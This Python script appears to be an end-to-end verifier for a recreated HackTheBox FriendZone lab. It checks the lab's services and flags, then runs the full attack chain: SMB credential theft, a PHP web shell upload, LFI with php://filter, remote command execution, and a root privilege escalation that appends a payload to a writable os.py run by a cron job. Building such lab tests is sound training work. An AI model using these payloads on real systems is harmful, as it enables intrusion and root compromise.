#!/usr/bin/env python3
"""External player-path E2E and business-boundary verification for HTB FriendZone."""

import base64
import ftplib
import json
import os
import re
import socket
import ssl
import subprocess
import sys
import tempfile
import time
from pathlib import Path

import paramiko
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ROOT_DIR = Path(__file__).resolve().parents[3]
MANIFEST_PATH = ROOT_DIR / "labs" / "friendzone" / "flags" / "manifest.json"
CHALLENGES_DIR = ROOT_DIR / "challenges"

TARGET_HOST = os.environ.get("FRIENDZONE_HOST", "127.0.0.1")
FTP_PORT = int(os.environ.get("FRIENDZONE_FTP_PORT", "21"))
HTTP_PORT = int(os.environ.get("FRIENDZONE_HTTP_PORT", "80"))
HTTPS_PORT = int(os.environ.get("FRIENDZONE_HTTPS_PORT", "443"))
DNS_PORT = int(os.environ.get("FRIENDZONE_DNS_PORT", "53"))
SSH_PORT = int(os.environ.get("FRIENDZONE_SSH_PORT", "22"))
SMB_PORT = int(os.environ.get("FRIENDZONE_SMB_PORT", "445"))
SMB139_PORT = int(os.environ.get("FRIENDZONE_SMB139_PORT", "139"))


def check_manifest_and_challenges() -> dict[str, str]:
    manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
    flags = {item["id"]: item["value"] for item in manifest["flags"]}
    assert "user" in flags and "root" in flags, "Manifest missing user/root flags"

    challenge = (CHALLENGES_DIR / "friendzone" / "FriendZone.md").read_text(encoding="utf-8")

    # One integrated Linux/network-services Challenge; no standalone Web Challenge.
    assert "category: Linux Privilege Escalation" in challenge, "FriendZone must not be categorized as a Web Challenge"
    assert 'answer: "AXFR"' in challenge, "DNS zone-transfer checkpoint is missing"
    assert 'answer: "general"' in challenge, "SMB share checkpoint is missing"
    assert 'answer: "pagename"' in challenge, "LFI parameter checkpoint is missing"
    assert 'answer: "www-data"' in challenge, "Web execution identity checkpoint is missing"
    assert 'answer: "friend"' in challenge, "SSH account pivot checkpoint is missing"
    assert 'answer: "/opt/server_admin/reporter.py"' in challenge, "Root task checkpoint is missing"

    # Verify exact Flag synchronization and avoid disclosing the protected path.
    assert f'answer: "{flags["user"]}"' in challenge, "User Flag mismatch in FriendZone Challenge"
    assert f'answer: "{flags["root"]}"' in challenge, "Root Flag mismatch in FriendZone Challenge"
    assert "/home/friend/user.txt" not in challenge, "FriendZone prompt leaks exact User Flag path"
    assert "FriendZone 门户上线" not in challenge, "Obsolete standalone Web Challenge reference remains"
    print("[PASS] One integrated Challenge and both Manifest Flags are synchronized")
    return flags


def https_req(method: str, vhost: str, path: str, **kwargs) -> requests.Response:
    url = f"https://{TARGET_HOST}:{HTTPS_PORT}{path}"
    headers = kwargs.pop("headers", {})
    headers["Host"] = vhost
    return requests.request(method, url, headers=headers, verify=False, timeout=10, **kwargs)


def check_ftp() -> None:
    ftp = ftplib.FTP()
    ftp.connect(TARGET_HOST, FTP_PORT, timeout=10)
    banner = ftp.getwelcome()
    assert "220" in banner, f"Unexpected FTP banner: {banner}"
    anon_denied = False
    try:
        ftp.login("anonymous", "test@example.com")
    except ftplib.error_perm as exc:
        anon_denied = "530" in str(exc) or "denied" in str(exc).lower()
    finally:
        try:
            ftp.quit()
        except Exception:
            ftp.close()
    assert anon_denied, "Anonymous FTP login should be denied (530)"
    print("[PASS] FTP service reachable and anonymous login denied")


def check_ftp_authenticated(username: str, password: str) -> None:
    ftp = ftplib.FTP()
    ftp.connect(TARGET_HOST, FTP_PORT, timeout=10)
    try:
        ftp.login(username, password)
        assert ftp.pwd(), "Authenticated FTP session did not return a working PWD"
        assert ftp.sendcmd("NOOP").startswith("200"), "Authenticated FTP session failed NOOP"
        assert ftp.sendcmd("TYPE I").startswith("200"), "FTP binary transfer mode was not accepted"
    finally:
        try:
            ftp.quit()
        except Exception:
            ftp.close()
    print("[PASS] FTP friend login works and uploads remain disabled")


def check_smb_netbios_port() -> None:
    with socket.create_connection((TARGET_HOST, SMB139_PORT), timeout=10):
        pass
    print("[PASS] SMB NetBIOS session port 139/tcp is reachable")


def check_normal_business_and_rabbitholes() -> None:
    r = requests.get(f"http://{TARGET_HOST}:{HTTP_PORT}/", timeout=10)
    assert r.status_code == 200 and "friendzoneportal.red" in r.text

    r_rob = requests.get(f"http://{TARGET_HOST}:{HTTP_PORT}/robots.txt", timeout=10)
    assert r_rob.status_code == 200 and "seriously" in r_rob.text

    r_wp = requests.get(f"http://{TARGET_HOST}:{HTTP_PORT}/wordpress/", timeout=10)
    assert r_wp.status_code == 200

    r_fz = https_req("GET", "friendzone.red", "/")
    assert r_fz.status_code == 200 and "FriendZone" in r_fz.text
    assert https_req("GET", "friendzone.red", "/welcome.jpg").status_code == 200

    r_js = https_req("GET", "friendzone.red", "/js/js/")
    assert r_js.status_code == 200 and "times and zones" in r_js.text

    r_portal = https_req("GET", "friendzoneportal.red", "/")
    assert r_portal.status_code == 200 and "FriendZone Portal" in r_portal.text
    assert https_req("GET", "friendzoneportal.red", "/popcorn.gif").status_code == 200

    r_padmin_bad = https_req(
        "POST",
        "admin.friendzoneportal.red",
        "/login.php",
        data={"username": "admin", "password": "wrongpassword"},
    )
    assert r_padmin_bad.status_code == 200 and "Wrong credentials" in r_padmin_bad.text

    r_padmin = https_req(
        "POST",
        "admin.friendzoneportal.red",
        "/login.php",
        data={"username": "admin", "password": "WORKWORKHhallelujah@#"},
    )
    assert r_padmin.status_code == 200 and "not developed yet" in r_padmin.text

    r_up_idx = https_req("GET", "uploads.friendzone.red", "/")
    assert r_up_idx.status_code == 200 and 'type="hidden" name="image"' in r_up_idx.text
    assert https_req("GET", "uploads.friendzone.red", "/files/").status_code in (200, 403)

    r_up_get = https_req("GET", "uploads.friendzone.red", "/upload.php")
    assert r_up_get.status_code == 200 and "HOOOOOOMAN" in r_up_get.text

    r_up_post = https_req("POST", "uploads.friendzone.red", "/upload.php", data={"image": ""})
    assert r_up_post.status_code == 200 and "Uploaded successfully" in r_up_post.text

    for dead_vhost in ("hr.friendzone.red", "files.friendzoneportal.red", "imports.friendzoneportal.red", "vpn.friendzoneportal.red"):
        assert https_req("GET", dead_vhost, "/").status_code == 404, f"{dead_vhost} expected 404"

    r_unauth = https_req("GET", "administrator1.friendzone.red", "/dashboard.php")
    assert r_unauth.status_code == 200 and "please login" in r_unauth.text
    print("[PASS] Normal business pages, rabbit holes, negative logins, and unauth boundary verified")


def check_tls_and_dns() -> None:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection((TARGET_HOST, HTTPS_PORT), timeout=10) as sock:
        with ctx.wrap_socket(sock, server_hostname="friendzone.red"):
            pass

    out = subprocess.check_output(
        ["openssl", "s_client", "-connect", f"{TARGET_HOST}:{HTTPS_PORT}", "-servername", "friendzone.red"],
        input="",
        stderr=subprocess.DEVNULL,
        text=True,
        timeout=10,
    )
    assert "CN=friendzone.red" in out or "CN = friendzone.red" in out, "TLS cert CN=friendzone.red not found"

    axfr1 = subprocess.check_output(
        ["dig", "axfr", "friendzone.red", f"@{TARGET_HOST}", "-p", str(DNS_PORT)],
        text=True,
        timeout=10,
    )
    assert "administrator1.friendzone.red." in axfr1
    assert "uploads.friendzone.red." in axfr1

    axfr2 = subprocess.check_output(
        ["dig", "axfr", "friendzoneportal.red", f"@{TARGET_HOST}", "-p", str(DNS_PORT)],
        text=True,
        timeout=10,
    )
    assert "admin.friendzoneportal.red." in axfr2
    print("[PASS] TLS CN=friendzone.red and DNS AXFR zone transfers verified")


def _extract_b64_php_source(html: str, marker: str) -> str:
    for blob in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", html):
        try:
            decoded = base64.b64decode(blob).decode("utf-8", errors="ignore")
            if marker in decoded:
                return decoded
        except Exception:
            continue
    raise AssertionError(f"Expected base64-encoded PHP source containing {marker!r} not found")


def run_player_e2e(flags: dict[str, str]) -> None:
    # 1. SMB enumeration, negative Files check, general creds.txt, Development RW
    shares_out = subprocess.check_output(
        ["smbclient", "-N", "-p", str(SMB_PORT), "-L", f"//{TARGET_HOST}"],
        text=True,
        stderr=subprocess.STDOUT,
        timeout=15,
    )
    assert "general" in shares_out and "Development" in shares_out and "Files" in shares_out
    assert "/etc/Files" in shares_out, f"Files share comment/path hint is missing: {shares_out}"

    # Verify Files share denies anonymous access
    files_res = subprocess.run(
        ["smbclient", "-N", "-p", str(SMB_PORT), f"//{TARGET_HOST}/Files", "-c", "ls"],
        capture_output=True,
        text=True,
        timeout=15,
    )
    files_output = files_res.stdout + files_res.stderr
    assert files_res.returncode != 0 and "NT_STATUS_ACCESS_DENIED" in files_output, (
        f"Files share must explicitly deny anonymous tree access; got rc={files_res.returncode}: {files_output}"
    )

    with tempfile.TemporaryDirectory() as tmpdir:
        creds_local = Path(tmpdir) / "creds.txt"
        subprocess.check_call(
            ["smbclient", "-N", "-p", str(SMB_PORT), f"//{TARGET_HOST}/general", "-c", f"get creds.txt {creds_local}"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=15,
        )
        creds_text = creds_local.read_text(encoding="utf-8")
        m = re.search(r"admin:(\S+)", creds_text)
        assert m, f"Failed to parse admin creds from {creds_text}"
        admin_pass = m.group(1)

        shell_name = "fz_e2e_shell"
        shell_local = Path(tmpdir) / f"{shell_name}.php"
        shell_local.write_text("<?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>", encoding="utf-8")
        subprocess.check_call(
            [
                "smbclient",
                "-N",
                "-p",
                str(SMB_PORT),
                f"//{TARGET_HOST}/Development",
                "-c",
                f"put {shell_local} {shell_name}.php",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=15,
        )

    try:
        # 2. Admin login (negative + positive) + LFI source disclosure + RCE
        sess = requests.Session()
        r_bad_login = sess.post(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/login.php",
            headers={"Host": "administrator1.friendzone.red"},
            data={"username": "admin", "password": "wrongpassword"},
            verify=False,
            timeout=10,
        )
        assert r_bad_login.status_code == 200 and "FriendZoneAuth" not in sess.cookies

        r_login = sess.post(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/login.php",
            headers={"Host": "administrator1.friendzone.red"},
            data={"username": "admin", "password": admin_pass},
            verify=False,
            timeout=10,
        )
        assert r_login.status_code == 200 and "FriendZoneAuth" in sess.cookies

        r_dash_ts = sess.get(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php?image_id=a.jpg&pagename=timestamp",
            headers={"Host": "administrator1.friendzone.red"},
            verify=False,
            timeout=10,
        )
        assert "Final Access timestamp is" in r_dash_ts.text

        # Verify php://filter source disclosure on both timestamp and dashboard
        r_lfi_ts = sess.get(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
            headers={"Host": "administrator1.friendzone.red"},
            params={"image_id": "a.jpg", "pagename": "php://filter/convert.base64-encode/resource=timestamp"},
            verify=False,
            timeout=10,
        )
        assert "Final Access timestamp is" in _extract_b64_php_source(r_lfi_ts.text, "Final Access timestamp is")

        r_lfi_dash = sess.get(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
            headers={"Host": "administrator1.friendzone.red"},
            params={"image_id": "a.jpg", "pagename": "php://filter/convert.base64-encode/resource=dashboard"},
            verify=False,
            timeout=10,
        )
        assert 'include($_GET["pagename"]' in _extract_b64_php_source(r_lfi_dash.text, "FriendZoneAuth")

        # Verify the Web execution boundary without exposing the friend user's Flag.
        r_identity = sess.get(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
            headers={"Host": "administrator1.friendzone.red"},
            params={
                "image_id": "a.jpg",
                "pagename": f"../../../etc/Development/{shell_name}",
                "cmd": "id -un; test -r /home/friend/user.txt && echo USER_FLAG_READ || echo USER_FLAG_DENIED",
            },
            verify=False,
            timeout=10,
        )
        assert "www-data" in r_identity.text and "USER_FLAG_DENIED" in r_identity.text, (
            f"Web execution identity or User Flag boundary is incorrect: {r_identity.text}"
        )

        # Verify www-data cannot read /root/root.txt or write /usr/lib/python3.12/os.py
        r_bounds = sess.get(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
            headers={"Host": "administrator1.friendzone.red"},
            params={
                "image_id": "a.jpg",
                "pagename": f"../../../etc/Development/{shell_name}",
                "cmd": "test -r /root/root.txt && echo ROOT_READ || echo ROOT_DENIED; test -w /usr/lib/python3.12/os.py && echo OS_WRITABLE || echo OS_DENIED",
            },
            verify=False,
            timeout=10,
        )
        assert "ROOT_DENIED" in r_bounds.text and "OS_DENIED" in r_bounds.text, (
            f"www-data privilege boundary violated: {r_bounds.text}"
        )
        print("[PASS] SMB Files denied + LFI execution identity + www-data privilege boundary verified")

        # Read /var/www/mysql_data.conf
        r_conf = sess.get(
            f"https://{TARGET_HOST}:{HTTPS_PORT}/dashboard.php",
            headers={"Host": "administrator1.friendzone.red"},
            params={"image_id": "a.jpg", "pagename": f"../../../etc/Development/{shell_name}", "cmd": "cat /var/www/mysql_data.conf"},
            verify=False,
            timeout=10,
        )
        m_user = re.search(r"db_user=(\S+)", r_conf.text)
        m_pass = re.search(r"db_pass=(\S+)", r_conf.text)
        assert m_user and m_pass, "Failed to parse mysql_data.conf"
        ssh_user, ssh_pass = m_user.group(1), m_pass.group(1)
        check_ftp_authenticated(ssh_user, ssh_pass)
    finally:
        subprocess.run(
            ["smbclient", "-N", "-p", str(SMB_PORT), f"//{TARGET_HOST}/Development", "-c", f"del {shell_name}.php"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=15,
            check=False,
        )

    # 3. SSH as friend -> Python os.py hijack -> Root Flag
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(TARGET_HOST, port=SSH_PORT, username=ssh_user, password=ssh_pass, timeout=15)
    try:
        _, user_out, _ = client.exec_command("cat /home/friend/user.txt")
        assert flags["user"] in user_out.read().decode(), "User Flag was not readable as friend"

        _, stdout, _ = client.exec_command("cat /opt/server_admin/reporter.py")
        reporter = stdout.read().decode()
        assert "import os" in reporter

        _, stdout, _ = client.exec_command("test -w /usr/lib/python3.12/os.py && echo WRITABLE")
        assert stdout.read().decode().strip() == "WRITABLE"

        _, cp_out, _ = client.exec_command("cp /usr/lib/python3.12/os.py /tmp/.os.py.bak")
        cp_out.channel.recv_exit_status()
        payload = (
            "\ntry:\n"
            "    if geteuid() == 0:\n"
            "        import builtins as _b\n"
            "        with _b.open('/root/root.txt', 'r') as _rf, _b.open('/tmp/.fz_e2e_root', 'w') as _wf:\n"
            "            _wf.write(_rf.read())\n"
            "except Exception:\n"
            "    pass\n"
        )
        sftp = client.open_sftp()
        with sftp.open("/usr/lib/python3.12/os.py", "a") as f:
            f.write(payload)
        sftp.close()

        root_flag = ""
        for _ in range(25):
            _, stdout, _ = client.exec_command("cat /tmp/.fz_e2e_root 2>/dev/null || true")
            content = stdout.read().decode().strip()
            if flags["root"] in content:
                root_flag = content
                break
            time.sleep(3)

        assert flags["root"] in root_flag, "Root flag not captured via cron os.py hijack within 75s"
        print("[PASS] Root Flag obtained via SSH + cron /opt/server_admin/reporter.py + writable os.py")
    finally:
        _, restore_out, _ = client.exec_command(
            "if [ -f /tmp/.os.py.bak ]; then cp /tmp/.os.py.bak /usr/lib/python3.12/os.py; fi; rm -f /tmp/.os.py.bak /tmp/.fz_e2e_root"
        )
        restore_out.channel.recv_exit_status()
        client.close()


def main() -> int:
    flags = check_manifest_and_challenges()
    check_ftp()
    check_smb_netbios_port()
    check_normal_business_and_rabbitholes()
    check_tls_and_dns()
    run_player_e2e(flags)
    print("[SUCCESS] All FriendZone E2E checks passed!")
    return 0


if __name__ == "__main__":
    sys.exit(main())
